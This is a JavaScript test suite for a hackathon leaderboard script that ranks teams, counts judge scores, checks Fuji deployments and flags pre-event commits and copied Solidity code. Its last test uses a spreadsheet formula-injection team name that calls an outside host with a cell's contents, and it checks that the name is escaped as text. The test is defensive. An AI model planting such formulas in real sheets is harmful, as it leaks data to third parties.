'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadSource } = require('./load');

const src = loadSource();

function autoRow(when, team, deployment, total, flags = '') {
  const row = new Array(src.AUTO_HEADERS.length).fill('');
  row[src.AUTO_COL.when] = when;
  row[src.AUTO_COL.team] = team;
  row[src.AUTO_COL.track] = 'ShopCredit';
  row[src.AUTO_COL.deployment] = deployment;
  row[src.AUTO_COL.total] = total;
  row[src.AUTO_COL.flags] = flags;
  return row;
}

function judgeRow(judge, team, total) {
  return [new Date(), judge, team, 0, 0, 0, 0, total, ''];
}

test('the newest submission per team counts, and a re-check at the same time replaces the row above it', () => {
  const t1 = new Date('2026-11-28T12:00:00Z');
  const t2 = new Date('2026-11-28T13:00:00Z');
  const latest = src.latestPerTeam_([
    autoRow(t2, 'Nix', 10, 40),
    autoRow(t1, 'nix ', 10, 20),
    autoRow(t2, 'NIX', 10, 50),
  ]);
  assert.equal(latest.length, 1);
  assert.equal(latest[0][src.AUTO_COL.total], 50);
});

test('each judge counts once per team, test scores never count, and teams are ranked by total', () => {
  const when = new Date('2026-11-28T12:00:00Z');
  const rows = src.leaderboardRows_(
    [autoRow(when, 'Alpha', 10, 40), autoRow(when, 'Beta', 10, 50)],
    [
      judgeRow('Ann', 'alpha', 10),
      judgeRow('ann', 'Alpha', 30),
      judgeRow('Ben', 'Alpha', 50),
      judgeRow('TEST run', 'Beta', 50),
      judgeRow('Test judge', 'Beta', 50),
      judgeRow('test_2', 'Beta', 50),
    ]
  );
  assert.deepEqual(
    [...rows.map((r) => [r[0], r[1], r[4], r[6]])],
    [
      [1, 'Alpha', 40, 80],
      [2, 'Beta', 0, 50],
    ]
  );
});

test('only a working Fuji deployment is eligible for a prize, and a failed check says so', () => {
  const when = new Date();
  const [noDeploy] = src.leaderboardRows_([autoRow(when, 'A', 0, 30)], []);
  const [failed] = src.leaderboardRows_([autoRow(when, 'B', 0, 30, 'Fuji check failed; re-check this team')], []);
  assert.equal(noDeploy[7], 'No; no working Fuji deployment');
  assert.equal(failed[7], 'Check failed; re-check');
});

test('commits and a repository created before the event are flagged for the judges', () => {
  const start = '2026-11-28T09:00:00+02:00';
  const commits = [
    { commit: { author: { date: '2026-11-27T10:00:00Z' } } },
    { commit: { author: { date: '2026-11-28T10:00:00Z' } } },
  ];
  const counts = src.commitCounts_(commits, start);
  assert.deepEqual({ ...counts }, { before: 1, total: 2 });
  const earlier = src.earlierWork_({ created: '2026-11-01T00:00:00Z', commitsBefore: 1, commitsTotal: 2 }, start);
  assert.match(earlier.flag, /before today/);
  assert.match(earlier.note, /Repository created 2026-11-01; 1 of 2 commits/);
  assert.equal(
    src.earlierWork_({ created: '2026-11-28T09:30:00Z', commitsBefore: 0, commitsTotal: 3 }, start).flag,
    ''
  );
});

test('access control is recognised in its common forms and not in a contract without it', () => {
  assert.ok(src.hasAccessControl_('modifier onlyMember() { _; }'));
  assert.ok(src.hasAccessControl_('function f() external { require(msg.sender == owner); }'));
  assert.ok(!src.hasAccessControl_('contract X { function f() external {} } // onlyOwner in a comment'));
});

test('tests, dependencies and contracts are told apart by path', () => {
  assert.ok(src.isTestPath_('test/LayBy.t.sol') && src.isTestPath_('src/a.test.js'));
  assert.ok(src.isVendorPath_('lib/forge-std/src/Test.sol'));
  assert.ok(!src.isContractPath_('.deps/npm/@openzeppelin/contracts/access/Ownable.sol'));
  assert.ok(!src.isReadmePath_('.deps/npm/@openzeppelin/contracts/README.md'));
  assert.ok(src.isContractPath_('contracts/LayBy.sol'));
  assert.ok(!src.isContractPath_('script/Deploy.s.sol') && !src.isContractPath_('test/LayBy.t.sol'));
});

test('the starter contract earns no access-control points, even with lines added to it', () => {
  assert.equal(src.accessControlScore_(src.STARTER_SOURCE), 0);
  const tweaked = src.STARTER_SOURCE.replace('updateCount += 1;', 'updateCount += 2;');
  assert.equal(src.accessControlScore_(tweaked), 0);
  const own =
    src.STARTER_SOURCE +
    '\ncontract Vault { mapping(address => bool) public isMember; function pay() external { require(isMember[msg.sender], "members only"); } }';
  assert.equal(src.accessControlScore_(own), 5);
});

test("copied libraries and framework examples are never read as the team's own code", () => {
  assert.ok(src.isVendorPath_('contracts/@openzeppelin/contracts/access/Ownable.sol'));
  assert.ok(src.isVendorPath_('src/openzeppelin-contracts/token/ERC20.sol'));
  assert.ok(!src.isVendorPath_('contracts/MyVault.sol'));
  for (const path of [
    'contracts/Lock.sol',
    'src/Counter.sol',
    'contracts/2_Owner.sol',
    'test/Counter.t.sol',
    'test/Lock.ts',
  ]) {
    assert.ok(src.isTemplatePath_(path), path);
  }
  assert.ok(!src.isTemplatePath_('contracts/LayBy.sol'));
});

test('a placeholder in the test folder is not a test', () => {
  assert.ok(!src.isTestPath_('test/.gitkeep'));
  assert.ok(src.isTestPath_('test/vault/Vault.t.sol'));
});

test('equal totals share a rank', () => {
  const when = new Date();
  const rows = src.leaderboardRows_(
    [autoRow(when, 'A', 10, 50), autoRow(when, 'B', 10, 40), autoRow(when, 'C', 10, 40), autoRow(when, 'D', 10, 30)],
    []
  );
  assert.deepEqual(
    [...rows].map((r) => r[0]),
    [1, 2, 2, 4]
  );
});

test('a team name read back from the sheet as a formula is written to the leaderboard as text', () => {
  const when = new Date();
  const [row] = src.leaderboardRows_([autoRow(when, '=IMPORTDATA("https://example.org/?"&A1)', 10, 40, '+flag')], []);
  assert.equal(row[1], '\'=IMPORTDATA("https://example.org/?"&A1)');
  assert.equal(row[8], "'+flag");
});
